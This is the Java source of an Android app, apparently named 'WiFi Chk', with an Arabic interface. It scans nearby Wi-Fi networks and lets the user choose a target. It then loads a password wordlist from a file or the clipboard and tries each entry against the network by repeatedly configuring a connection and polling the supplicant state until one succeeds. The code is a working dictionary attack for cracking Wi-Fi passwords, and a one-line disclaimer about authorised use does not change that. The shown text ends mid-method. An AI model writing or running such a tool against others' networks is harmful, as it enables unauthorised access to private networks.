package com.tyz.wifichk;

import android.Manifest;
import android.content.BroadcastReceiver;
import android.content.ClipboardManager;
import android.content.ClipData;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Canvas;
import android.graphics.Paint;
import android.graphics.RectF;
import android.graphics.Typeface;
import android.graphics.drawable.Drawable;
import android.graphics.drawable.GradientDrawable;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkInfo;
import android.net.NetworkRequest;
import android.net.Uri;
import android.net.wifi.ScanResult;
import android.net.wifi.SupplicantState;
import android.net.wifi.WifiConfiguration;
import android.net.wifi.WifiManager;
import android.net.wifi.WifiNetworkSpecifier;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.OpenableColumns;
import android.text.TextUtils;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.inputmethod.EditorInfo;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;

public class MainActivity extends android.app.Activity {

    private static final int PERM_REQ = 100;
    private static final int FILE_PICK = 200;

    // ─── PALETTE ───────────────────────────────────────────────
    private static final int BG        = 0xFF0D0D0D;
    private static final int SURFACE   = 0xFF161616;
    private static final int CARD      = 0xFF1C1C1E;
    private static final int DIVIDER   = 0xFF2A2A2C;
    private static final int TXT       = 0xFFE5E5E7;
    private static final int TXT_SEC   = 0xFF8E8E93;
    private static final int ACCENT    = 0xFF0A84FF;
    private static final int GREEN     = 0xFF30D158;
    private static final int RED       = 0xFFFF453A;
    private static final int ORANGE    = 0xFFFF9F0A;
    private static final int CYAN      = 0xFF64D2FF;

    private WifiManager wifiManager;
    private ConnectivityManager connManager;
    private Handler handler = new Handler(Looper.getMainLooper());

    // tabs
    private static final int TAB_SCAN = 0;
    private static final int TAB_ATTACK = 1;
    private static final int TAB_INFO = 2;
    private int currentTab = TAB_SCAN;

    // scan tab
    private LinearLayout scanPage;
    private LinearLayout networkListLayout;
    private TextView scanStatus;

    // attack tab
    private LinearLayout attackPage;
    private TextView targetLabel;
    private TextView timerLabel;
    private TextView wlLabel;
    private ProgressBar progressBar;
    private TextView progressText;
    private LinearLayout passwordListLayout;
    private ScrollView passwordScroll;
    private View startBtn;
    private TextView startBtnLabel;
    private View resultBanner;
    private TextView resultText;

    // info tab
    private LinearLayout infoPage;

    // bottom nav
    private View navScan, navAttack, navInfo;
    private TextView navScanLabel, navAttackLabel, navInfoLabel;
    private View navScanDot, navAttackDot, navInfoDot;

    // state
    private String selectedSSID = null;
    private String selectedBSSID = null;
    private List<String> wordlist = new ArrayList<>();
    private String wlFileName = "";
    private List<View> passwordRows = new ArrayList<>();
    private List<TextView> statusLabels = new ArrayList<>();

    private ConnectivityManager.NetworkCallback activeCallback = null;
    private volatile boolean running = false;
    private volatile boolean stopRequested = false;
    private long startTime = 0;
    private int currentIndex = 0;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        wifiManager = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
        connManager = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);

        // status bar color
        if (Build.VERSION.SDK_INT >= 21) {
            getWindow().setStatusBarColor(BG);
            getWindow().setNavigationBarColor(SURFACE);
        }

        setContentView(buildUI());
        requestPerms();
    }

    private void requestPerms() {
        List<String> p = new ArrayList<>();
        p.add(Manifest.permission.ACCESS_FINE_LOCATION);
        p.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        if (Build.VERSION.SDK_INT >= 33) p.add(Manifest.permission.NEARBY_WIFI_DEVICES);
        boolean need = false;
        for (String s : p) if (checkSelfPermission(s) != PackageManager.PERMISSION_GRANTED) { need = true; break; }
        if (need) requestPermissions(p.toArray(new String[0]), PERM_REQ);
        else startScan();
    }

    @Override
    public void onRequestPermissionsResult(int r, String[] p, int[] g) {
        if (r == PERM_REQ) {
            boolean ok = true;
            for (int v : g) if (v != PackageManager.PERMISSION_GRANTED) { ok = false; break; }
            if (ok) startScan();
        }
    }

    // ═══════════════════════════════════════════════════════════
    //  MAIN UI
    // ═══════════════════════════════════════════════════════════

    private View buildUI() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(BG);

        FrameLayout content = new FrameLayout(this);

        scanPage = buildScanPage();
        attackPage = buildAttackPage();
        infoPage = buildInfoPage();

        content.addView(scanPage, frameFill());
        content.addView(attackPage, frameFill());
        content.addView(infoPage, frameFill());

        attackPage.setVisibility(View.GONE);
        infoPage.setVisibility(View.GONE);

        root.addView(content, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f));
        root.addView(buildBottomNav(), matchWrap());

        return root;
    }

    // ═══════════════════════════════════════════════════════════
    //  SCAN PAGE
    // ═══════════════════════════════════════════════════════════

    private LinearLayout buildScanPage() {
        LinearLayout page = vStack();
        page.setBackgroundColor(BG);

        // header
        LinearLayout header = hStack();
        header.setPadding(dp(20), dp(52), dp(20), dp(16));

        TextView title = label("الشبكات", 24, TXT, true);
        header.addView(title, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        // scan button
        TextView scanBtn = label("تحديث", 15, ACCENT, true);
        scanBtn.setPadding(dp(16), dp(8), dp(16), dp(8));
        scanBtn.setBackground(pill(0x1A0A84FF, dp(16)));
        scanBtn.setOnClickListener(v -> startScan());
        header.addView(scanBtn);

        page.addView(header, matchWrap());

        // scan status
        scanStatus = label("جاري البحث...", 13, TXT_SEC, false);
        scanStatus.setPadding(dp(20), 0, dp(20), dp(8));
        page.addView(scanStatus, matchWrap());

        // network list
        ScrollView scroll = new ScrollView(this);
        scroll.setClipToPadding(false);
        networkListLayout = vStack();
        networkListLayout.setPadding(dp(16), 0, dp(16), dp(16));
        scroll.addView(networkListLayout);
        page.addView(scroll, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f));

        return page;
    }

    // ═══════════════════════════════════════════════════════════
    //  ATTACK PAGE
    // ═══════════════════════════════════════════════════════════

    private LinearLayout buildAttackPage() {
        LinearLayout page = vStack();
        page.setBackgroundColor(BG);

        // header
        LinearLayout header = hStack();
        header.setPadding(dp(20), dp(52), dp(20), dp(16));

        TextView title = label("الفحص", 24, TXT, true);
        header.addView(title, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        // start/stop button
        startBtnLabel = label("ابدأ", 15, 0xFF000000, true);
        startBtnLabel.setGravity(Gravity.CENTER);
        startBtnLabel.setPadding(dp(24), dp(10), dp(24), dp(10));
        startBtnLabel.setBackground(pill(ACCENT, dp(20)));
        startBtnLabel.setOnClickListener(v -> onStartStop());
        startBtn = startBtnLabel;
        header.addView(startBtnLabel);

        page.addView(header, matchWrap());

        // ── target card ──
        LinearLayout targetCard = vStack();
        targetCard.setBackground(roundRect(CARD, dp(14)));
        targetCard.setPadding(dp(16), dp(14), dp(16), dp(14));
        LinearLayout.LayoutParams tcLp = matchWrap();
        tcLp.leftMargin = dp(16); tcLp.rightMargin = dp(16);
        page.addView(targetCard, tcLp);

        TextView targetHint = label("الهدف", 11, TXT_SEC, true);
        targetCard.addView(targetHint, matchWrap());

        targetLabel = label("لم يتم الاختيار", 17, TXT, true);
        LinearLayout.LayoutParams tlLp = matchWrap();
        tlLp.topMargin = dp(2);
        targetCard.addView(targetLabel, tlLp);

        // ── timer + progress row ──
        LinearLayout statRow = hStack();
        statRow.setGravity(Gravity.CENTER_VERTICAL);
        LinearLayout.LayoutParams srLp = matchWrap();
        srLp.leftMargin = dp(16); srLp.rightMargin = dp(16); srLp.topMargin = dp(10);
        page.addView(statRow, srLp);

        timerLabel = label("0.0s", 14, TXT_SEC, true);
        timerLabel.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        statRow.addView(timerLabel);

        View spacer = new View(this);
        statRow.addView(spacer, new LinearLayout.LayoutParams(0, 1, 1f));

        progressText = label("0 / 0", 14, TXT_SEC, true);
        progressText.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        statRow.addView(progressText);

        // progress bar
        progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(100);
        progressBar.setProgress(0);
        progressBar.setIndeterminate(false);
        LinearLayout.LayoutParams pbLp = matchWrap();
        pbLp.topMargin = dp(8); pbLp.leftMargin = dp(16); pbLp.rightMargin = dp(16);
        pbLp.height = dp(3);
        page.addView(progressBar, pbLp);

        // ── wordlist row ──
        LinearLayout wlRow = hStack();
        wlRow.setGravity(Gravity.CENTER_VERTICAL);
        wlRow.setPadding(dp(16), dp(10), dp(16), dp(4));

        wlLabel = label("لا يوجد ملف", 14, TXT_SEC, false);
        wlRow.addView(wlLabel, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        // paste button
        TextView pasteBtn = label("لصق", 13, CYAN, true);
        pasteBtn.setPadding(dp(14), dp(6), dp(14), dp(6));
        pasteBtn.setBackground(pill(0x1A64D2FF, dp(12)));
        pasteBtn.setOnClickListener(v -> { if (!running) pasteWordlist(); });
        LinearLayout.LayoutParams pbtnLp = wrapWrap();
        pbtnLp.rightMargin = dp(8);
        wlRow.addView(pasteBtn, pbtnLp);

        // file button
        TextView fileBtn = label("ملف", 13, ACCENT, true);
        fileBtn.setPadding(dp(14), dp(6), dp(14), dp(6));
        fileBtn.setBackground(pill(0x1A0A84FF, dp(12)));
        fileBtn.setOnClickListener(v -> { if (!running) pickFile(); });
        wlRow.addView(fileBtn, wrapWrap());

        page.addView(wlRow, matchWrap());

        // ── result banner (hidden) ──
        resultText = label("", 15, 0xFF000000, true);
        resultText.setGravity(Gravity.CENTER);
        resultText.setPadding(dp(16), dp(10), dp(16), dp(10));
        resultBanner = resultText;
        LinearLayout.LayoutParams rbLp = matchWrap();
        rbLp.leftMargin = dp(16); rbLp.rightMargin = dp(16); rbLp.topMargin = dp(8);
        page.addView(resultBanner, rbLp);
        resultBanner.setVisibility(View.GONE);

        // ── password list ──
        passwordScroll = new ScrollView(this);
        passwordScroll.setClipToPadding(false);
        LinearLayout.LayoutParams psLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f);
        psLp.topMargin = dp(6);

        passwordListLayout = vStack();
        passwordListLayout.setPadding(dp(12), dp(4), dp(12), dp(16));
        passwordScroll.addView(passwordListLayout);
        page.addView(passwordScroll, psLp);

        return page;
    }

    // ═══════════════════════════════════════════════════════════
    //  INFO PAGE
    // ═══════════════════════════════════════════════════════════

    private LinearLayout buildInfoPage() {
        LinearLayout page = vStack();
        page.setBackgroundColor(BG);
        page.setPadding(dp(24), dp(52), dp(24), dp(24));

        TextView title = label("WiFi Chk", 28, TXT, true);
        title.setGravity(Gravity.CENTER);
        page.addView(title, matchWrap());

        TextView ver = label("v2.0", 14, TXT_SEC, false);
        ver.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams vLp = matchWrap(); vLp.topMargin = dp(2);
        page.addView(ver, vLp);

        // divider
        View div = new View(this);
        div.setBackgroundColor(DIVIDER);
        LinearLayout.LayoutParams dLp = matchWrap(); dLp.topMargin = dp(24); dLp.bottomMargin = dp(24); dLp.height = dp(1);
        page.addView(div, dLp);

        // steps card
        LinearLayout card = vStack();
        card.setBackground(roundRect(CARD, dp(14)));
        card.setPadding(dp(18), dp(16), dp(18), dp(16));
        page.addView(card, matchWrap());

        String[] steps = {
            "1.  افتح تاب \"الشبكات\" وامسح",
            "2.  اختر الشبكة المستهدفة",
            "3.  افتح تاب \"الفحص\"",
            "4.  حمّل ملف كلمات مرور أو الصق",
            "5.  اضغط \"ابدأ\" وانتظر",
        };
        for (int i = 0; i < steps.length; i++) {
            TextView step = label(steps[i], 14, TXT, false);
            step.setGravity(Gravity.RIGHT);
            step.setLineSpacing(dp(4), 1f);
            LinearLayout.LayoutParams sLp = matchWrap();
            if (i > 0) sLp.topMargin = dp(6);
            card.addView(step, sLp);
        }

        // disclaimer
        TextView disc = label("تذكير: غير مسؤول عن سوء الاستخدام.\nاستخدمه فقط على شبكات مصرح لك باختبارها.", 12, TXT_SEC, false);
        disc.setGravity(Gravity.CENTER);
        disc.setLineSpacing(dp(3), 1f);
        LinearLayout.LayoutParams dcLp = matchWrap(); dcLp.topMargin = dp(20);
        page.addView(disc, dcLp);

        // credit
        TextView credit = label("@4.tyz", 13, ACCENT, true);
        credit.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams crLp = matchWrap(); crLp.topMargin = dp(16);
        page.addView(credit, crLp);

        return page;
    }

    // ═══════════════════════════════════════════════════════════
    //  BOTTOM NAV
    // ═══════════════════════════════════════════════════════════

    private LinearLayout buildBottomNav() {
        LinearLayout nav = hStack();
        nav.setBackgroundColor(SURFACE);
        nav.setGravity(Gravity.CENTER);
        nav.setPadding(0, dp(6), 0, dp(10));

        // top line
        View line = new View(this);
        line.setBackgroundColor(DIVIDER);

        LinearLayout wrapper = vStack();
        wrapper.addView(line, new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(1)));
        wrapper.addView(nav, new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        // items
        LinearLayout s = buildNavItem("الشبكات");
        LinearLayout a = buildNavItem("الفحص");
        LinearLayout i = buildNavItem("حول");

        navScanLabel = (TextView) s.getChildAt(1);
        navAttackLabel = (TextView) a.getChildAt(1);
        navInfoLabel = (TextView) i.getChildAt(1);
        navScanDot = s.getChildAt(0);
        navAttackDot = a.getChildAt(0);
        navInfoDot = i.getChildAt(0);

        s.setOnClickListener(v -> switchTab(TAB_SCAN));
        a.setOnClickListener(v -> switchTab(TAB_ATTACK));
        i.setOnClickListener(v -> switchTab(TAB_INFO));

        navScan = s; navAttack = a; navInfo = i;

        nav.addView(s, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        nav.addView(a, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        nav.addView(i, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        updateNavColors();
        return wrapper;
    }

    private LinearLayout buildNavItem(String text) {
        LinearLayout col = vStack();
        col.setGravity(Gravity.CENTER_HORIZONTAL);
        col.setPadding(0, dp(8), 0, dp(2));
        col.setClickable(true);

        // dot indicator
        View dot = new View(this);
        dot.setBackground(pill(ACCENT, dp(2)));
        col.addView(dot, new LinearLayout.LayoutParams(dp(4), dp(4)));

        TextView lbl = label(text, 12, TXT_SEC, true);
        lbl.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams lp = wrapWrap();
        lp.topMargin = dp(4);
        col.addView(lbl, lp);

        return col;
    }

    private void switchTab(int tab) {
        if (running && tab != TAB_ATTACK) return;
        currentTab = tab;
        scanPage.setVisibility(tab == TAB_SCAN ? View.VISIBLE : View.GONE);
        attackPage.setVisibility(tab == TAB_ATTACK ? View.VISIBLE : View.GONE);
        infoPage.setVisibility(tab == TAB_INFO ? View.VISIBLE : View.GONE);
        updateNavColors();
    }

    private void updateNavColors() {
        navScanLabel.setTextColor(currentTab == TAB_SCAN ? TXT : TXT_SEC);
        navAttackLabel.setTextColor(currentTab == TAB_ATTACK ? TXT : TXT_SEC);
        navInfoLabel.setTextColor(currentTab == TAB_INFO ? TXT : TXT_SEC);
        navScanDot.setVisibility(currentTab == TAB_SCAN ? View.VISIBLE : View.INVISIBLE);
        navAttackDot.setVisibility(currentTab == TAB_ATTACK ? View.VISIBLE : View.INVISIBLE);
        navInfoDot.setVisibility(currentTab == TAB_INFO ? View.VISIBLE : View.INVISIBLE);
    }

    // ═══════════════════════════════════════════════════════════
    //  SCAN
    // ═══════════════════════════════════════════════════════════

    private void startScan() {
        if (!wifiManager.isWifiEnabled()) {
            scanStatus.setText("الواي فاي مطفي");
            scanStatus.setTextColor(RED);
            return;
        }
        scanStatus.setText("جاري البحث...");
        scanStatus.setTextColor(TXT_SEC);
        registerReceiver(new BroadcastReceiver() {
            @Override
            public void onReceive(Context ctx, Intent i) {
                try { unregisterReceiver(this); } catch (Exception ignored) {}
                showNetworks();
            }
        }, new IntentFilter(WifiManager.SCAN_RESULTS_AVAILABLE_ACTION));
        if (!wifiManager.startScan()) handler.postDelayed(this::showNetworks, 500);
    }

    private void showNetworks() {
        List<ScanResult> results;
        try { results = wifiManager.getScanResults(); } catch (SecurityException e) { return; }

        java.util.Map<String, ScanResult> best = new java.util.LinkedHashMap<>();
        for (ScanResult r : results) {
            if (r.SSID == null || r.SSID.isEmpty()) continue;
            ScanResult ex = best.get(r.SSID);
            if (ex == null || r.level > ex.level) best.put(r.SSID, r);
        }
        List<ScanResult> filtered = new ArrayList<>(best.values());
        Collections.sort(filtered, (a, b) -> b.level - a.level);

        scanStatus.setText(filtered.size() + " شبكة");
        scanStatus.setTextColor(TXT_SEC);

        networkListLayout.removeAllViews();
        for (ScanResult r : filtered) {
            LinearLayout card = hStack();
            card.setBackground(roundRect(CARD, dp(12)));
            card.setPadding(dp(16), dp(14), dp(16), dp(14));
            card.setGravity(Gravity.CENTER_VERTICAL);
            card.setClickable(true);

            // signal strength indicator (bars)
            int bars = WifiManager.calculateSignalLevel(r.level, 5);
            TextView sig = label(signalBars(bars), 16, signalColor(bars), true);
            sig.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
            sig.setLetterSpacing(0.1f);
            LinearLayout.LayoutParams sigLp = wrapWrap();
            sigLp.rightMargin = dp(14);
            card.addView(sig, sigLp);

            // network info column
            LinearLayout col = vStack();

            TextView name = label(r.SSID, 16, TXT, true);
            col.addView(name, matchWrap());

            String security = getSecurityType(r);
            String detail = security + "  ·  " + r.frequency + " MHz";
            TextView sub = label(detail, 11, TXT_SEC, false);
            LinearLayout.LayoutParams subLp = matchWrap();
            subLp.topMargin = dp(2);
            col.addView(sub, subLp);

            card.addView(col, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

            // arrow
            TextView arrow = label("›", 22, TXT_SEC, false);
            card.addView(arrow, wrapWrap());

            final ScanResult sr = r;
            card.setOnClickListener(v -> {
                selectedSSID = sr.SSID;
                selectedBSSID = sr.BSSID;
                targetLabel.setText(sr.SSID);
                targetLabel.setTextColor(TXT);
                switchTab(TAB_ATTACK);
            });

            LinearLayout.LayoutParams cLp = matchWrap();
            cLp.bottomMargin = dp(8);
            networkListLayout.addView(card, cLp);
        }
    }

    private String signalBars(int level) {
        // 0-4 bars using block chars
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < 4; i++) {
            sb.append(i < level ? "█" : "░");
        }
        return sb.toString();
    }

    private int signalColor(int level) {
        if (level >= 4) return GREEN;
        if (level >= 3) return ACCENT;
        if (level >= 2) return ORANGE;
        return RED;
    }

    private String getSecurityType(ScanResult r) {
        String caps = r.capabilities;
        if (caps.contains("WPA3")) return "WPA3";
        if (caps.contains("WPA2")) return "WPA2";
        if (caps.contains("WPA")) return "WPA";
        if (caps.contains("WEP")) return "WEP";
        return "Open";
    }

    // ═══════════════════════════════════════════════════════════
    //  FILE / PASTE
    // ═══════════════════════════════════════════════════════════

    private void pickFile() {
        if (running) return;
        Intent intent = new Intent(Intent.ACTION_OPEN_DOCUMENT);
        intent.addCategory(Intent.CATEGORY_OPENABLE);
        intent.setType("text/*");
        try { startActivityForResult(intent, FILE_PICK); }
        catch (Exception e) {
            Intent fb = new Intent(Intent.ACTION_GET_CONTENT);
            fb.setType("*/*");
            startActivityForResult(fb, FILE_PICK);
        }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        if (req == FILE_PICK && res == RESULT_OK && data != null && data.getData() != null) {
            loadWordlistFromUri(data.getData());
        }
    }

    private void pasteWordlist() {
        ClipboardManager clip = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
        if (clip == null || !clip.hasPrimaryClip()) {
            wlLabel.setText("الحافظة فارغة");
            wlLabel.setTextColor(RED);
            return;
        }
        ClipData cd = clip.getPrimaryClip();
        if (cd == null || cd.getItemCount() == 0) return;
        CharSequence text = cd.getItemAt(0).getText();
        if (text == null || text.length() == 0) {
            wlLabel.setText("الحافظة فارغة");
            wlLabel.setTextColor(RED);
            return;
        }

        wordlist.clear();
        String[] lines = text.toString().split("\\n");
        for (String line : lines) {
            line = line.trim();
            if (!line.isEmpty()) wordlist.add(line);
        }
        if (wordlist.isEmpty()) return;

        wlFileName = "clipboard";
        wlLabel.setText(wordlist.size() + " كلمة (ملصوقة)");
        wlLabel.setTextColor(CYAN);
        buildPasswordList();
    }

    private void loadWordlistFromUri(Uri uri) {
        wordlist.clear();
        try {
            String name = "wordlist.txt";
            try (Cursor c = getContentResolver().query(uri, null, null, null, null)) {
                if (c != null && c.moveToFirst()) {
                    int idx = c.getColumnIndex(OpenableColumns.DISPLAY_NAME);
                    if (idx >= 0) name = c.getString(idx);
                }
            }
            if (name.contains(".")) name = name.substring(0, name.lastIndexOf('.'));
            wlFileName = name;

            InputStream is = getContentResolver().openInputStream(uri);
            BufferedReader reader = new BufferedReader(new InputStreamReader(is));
            String line;
            while ((line = reader.readLine()) != null) {
                line = line.trim();
                if (!line.isEmpty()) wordlist.add(line);
            }
            reader.close();
        } catch (Exception e) {
            wordlist.clear();
            return;
        }

        if (wordlist.isEmpty()) return;

        wlLabel.setText(wordlist.size() + " كلمة  ·  " + wlFileName);
        wlLabel.setTextColor(TXT_SEC);
        buildPasswordList();
    }

    private void buildPasswordList() {
        passwordListLayout.removeAllViews();
        statusLabels.clear();
        passwordRows.clear();

        for (int i = 0; i < wordlist.size(); i++) {
            LinearLayout row = hStack();
            row.setPadding(dp(12), dp(8), dp(12), dp(8));
            row.setGravity(Gravity.CENTER_VERTICAL);
            if (i % 2 == 0) row.setBackgroundColor(0x08FFFFFF);

            // number
            TextView num = label(String.valueOf(i + 1), 12, TXT_SEC, true);
            num.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
            num.setGravity(Gravity.CENTER);
            row.addView(num, lp(dp(30), ViewGroup.LayoutParams.WRAP_CONTENT));

            // password
            TextView pass = label(wordlist.get(i), 14, TXT, false);
            pass.setTypeface(Typeface.MONOSPACE);
            pass.setSingleLine(true);
            pass.setEllipsize(TextUtils.TruncateAt.END);
            row.addView(pass, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

            // status
            TextView status = label("--", 11, TXT_SEC, true);
            status.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
            status.setGravity(Gravity.END);
            row.addView(status, lp(dp(72), ViewGroup.LayoutParams.WRAP_CONTENT));

            statusLabels.add(status);
            passwordRows.add(row);
            passwordListLayout.addView(row, matchWrap());
        }

        progressBar.setMax(wordlist.size());
        progressBar.setProgress(0);
        progressText.setText("0 / " + wordlist.size());
    }

    // ═══════════════════════════════════════════════════════════
    //  START / STOP
    // ═══════════════════════════════════════════════════════════

    private void onStartStop() {
        if (running) {
            stopRequested = true;
            startBtnLabel.setText("...");
            return;
        }

        if (selectedSSID == null) {
            targetLabel.setText("اختر شبكة أولا");
            targetLabel.setTextColor(RED);
            return;
        }
        if (wordlist.isEmpty()) {
            wlLabel.setText("حمّل ملف أو الصق كلمات مرور");
            wlLabel.setTextColor(RED);
            return;
        }

        // reset
        for (TextView tv : statusLabels) {
            tv.setText("--");
            tv.setTextColor(TXT_SEC);
        }
        resultBanner.setVisibility(View.GONE);

        running = true;
        stopRequested = false;
        legacyBlocked = false;
        currentIndex = 0;
        startTime = System.currentTimeMillis();
        startBtnLabel.setText("إيقاف");
        startBtnLabel.setBackground(pill(RED, dp(20)));
        progressBar.setMax(wordlist.size());
        progressBar.setProgress(0);

        runNext();
    }

    private void runNext() {
        if (stopRequested || currentIndex >= wordlist.size()) {
            handler.post(() -> finishCheck(false, null));
            return;
        }

        final int idx = currentIndex;
        final String pass = wordlist.get(idx);

        handler.post(() -> {
            if (idx < statusLabels.size()) {
                statusLabels.get(idx).setText("TESTING");
                statusLabels.get(idx).setTextColor(ORANGE);
            }
            progressBar.setProgress(idx + 1);
            progressText.setText((idx + 1) + " / " + wordlist.size());
            float elapsed = (System.currentTimeMillis() - startTime) / 1000f;
            timerLabel.setText(String.format("%.1fs", elapsed));

            if (idx < passwordListLayout.getChildCount()) {
                View child = passwordListLayout.getChildAt(idx);
                passwordScroll.smoothScrollTo(0, child.getTop());
            }
        });

        tryPassword(selectedSSID, pass, success -> {
            handler.post(() -> {
                if (idx < statusLabels.size()) {
                    if (success) {
                        statusLabels.get(idx).setText("FOUND");
                        statusLabels.get(idx).setTextColor(GREEN);
                    } else {
                        statusLabels.get(idx).setText("WRONG");
                        statusLabels.get(idx).setTextColor(0xFF555558);
                    }
                }
            });

            if (success) {
                handler.post(() -> finishCheck(true, pass));
            } else {
                currentIndex++;
                runNext();
            }
        });
    }

    private void finishCheck(boolean found, String password) {
        running = false;
        startBtnLabel.setText("ابدأ");
        startBtnLabel.setBackground(pill(ACCENT, dp(20)));

        float elapsed = (System.currentTimeMillis() - startTime) / 1000f;
        timerLabel.setText(String.format("%.1fs", elapsed));

        if (found && password != null) {
            resultText.setText("كلمة المرور:  " + password);
            resultText.setTextColor(0xFF000000);
            resultBanner.setBackground(roundRect(GREEN, dp(10)));
            resultBanner.setVisibility(View.VISIBLE);
        } else if (stopRequested) {
            resultText.setText("تم الإيقاف");
            resultText.setTextColor(TXT);
            resultBanner.setBackground(roundRect(0xFF333336, dp(10)));
            resultBanner.setVisibility(View.VISIBLE);
        } else {
            resultText.setText("لم يتم العثور على كلمة المرور");
            resultText.setTextColor(TXT);
            resultBanner.setBackground(roundRect(0xFF333336, dp(10)));
            resultBanner.setVisibility(View.VISIBLE);
        }
    }

    // ═══════════════════════════════════════════════════════════
    //  WIFI TEST ENGINE
    // ═══════════════════════════════════════════════════════════

    private interface PassCB { void onResult(boolean ok); }
    private interface LegacyCB { void onResult(Boolean ok); }
    private boolean legacyBlocked = false;

    private void tryPassword(String ssid, String pass, PassCB cb) {
        if (!legacyBlocked) {
            tryLegacyQuiet(ssid, pass, result -> {
                if (result != null) { cb.onResult(result); return; }
                legacyBlocked = true;
                if (Build.VERSION.SDK_INT >= 29) {
                    trySpecifier(ssid, pass, cb);
                } else cb.onResult(false);
            });
        } else if (Build.VERSION.SDK_INT >= 29) {
            trySpecifier(ssid, pass, cb);
        } else {
            cb.onResult(false);
        }
    }

    @SuppressWarnings("deprecation")
    private void tryLegacyQuiet(String ssid, String pass, LegacyCB cb) {
        // pre-cleanup
        try {
            List<WifiConfiguration> existing = wifiManager.getConfiguredNetworks();
            if (existing != null) {
                String quoted = "\"" + ssid + "\"";
                for (WifiConfiguration c : existing) {
                    if (quoted.equals(c.SSID)) wifiManager.removeNetwork(c.networkId);
                }
            }
        } catch (SecurityException ignored) {}

        WifiConfiguration cfg = new WifiConfiguration();
        cfg.SSID = "\"" + ssid + "\"";
        cfg.preSharedKey = "\"" + pass + "\"";
        cfg.allowedKeyManagement.set(WifiConfiguration.KeyMgmt.WPA_PSK);
        cfg.allowedProtocols.set(WifiConfiguration.Protocol.RSN);
        cfg.allowedProtocols.set(WifiConfiguration.Protocol.WPA);
        cfg.allowedPairwiseCiphers.set(WifiConfiguration.PairwiseCipher.CCMP);
        cfg.allowedPairwiseCiphers.set(WifiConfiguration.PairwiseCipher.TKIP);
        cfg.allowedGroupCiphers.set(WifiConfiguration.GroupCipher.CCMP);
        cfg.allowedGroupCiphers.set(WifiConfiguration.GroupCipher.TKIP);

        int id = wifiManager.addNetwork(cfg);
        if (id == -1) { cb.onResult(null); return; }

        wifiManager.disconnect();
        if (!wifiManager.enableNetwork(id, true)) {
            wifiManager.removeNetwork(id);
            cb.onResult(null); return;
        }
        wifiManager.reconnect();

        final int MAX_POLLS = 10;
        final int POLL_MS = 400;
        final int netId = id;
        final String targetSSID = ssid;

        new Thread(() -> {
            boolean connected = false;
            boolean handshakeSeen = false;

            for (int poll = 0; poll < MAX_POLLS; poll++) {
                try { Thread.sleep(POLL_MS); } catch (InterruptedException e) { break; }
                if (stopRequested) break;

                try {
                    android.net.wifi.WifiInfo wi = wifiManager.getConnectionInfo();
                    if (wi != null) {
                        SupplicantState ss = wi.getSupplicantState();
                        if (ss == SupplicantState.FOUR_WAY_HANDSHAKE
                                || ss == SupplicantState.GROUP_HANDSHAKE
                                || ss == SupplicantState.ASSOCIATING
                                || ss == SupplicantState.ASSOCIATED) {
                            handshakeSeen = true;
                        }
                        if (handshakeSeen && (ss == SupplicantState.DISCONNECTED
                                || ss == SupplicantState.INACTIVE)) {
                            break;
                        }
                    }
                } catch (Exception ignored) {}

                try {
                    @SuppressWarnings("deprecation")
                    NetworkInfo ni = connManager.getNetworkInfo(ConnectivityManager.TYPE_WIFI);
                    if (ni != null && ni.isConnected()) {
                        android.net.wifi.WifiInfo wi = wifiManager.getConnectionInfo();
                        if (wi != null && wi.getSSID() != null) {
                            String cur = wi.getSSID().replace("\"", "");
                            if (cur.equals(targetSSID)) { connected = true; break; }
                        }
                    }
                } catch (Exception ignored) {}

                try {
                    android.net.wifi.WifiInfo wi = wifiManager.getConnectionInfo();
                    if (wi != null && wi.getSupplicantState() == SupplicantState.COMPLETED) {
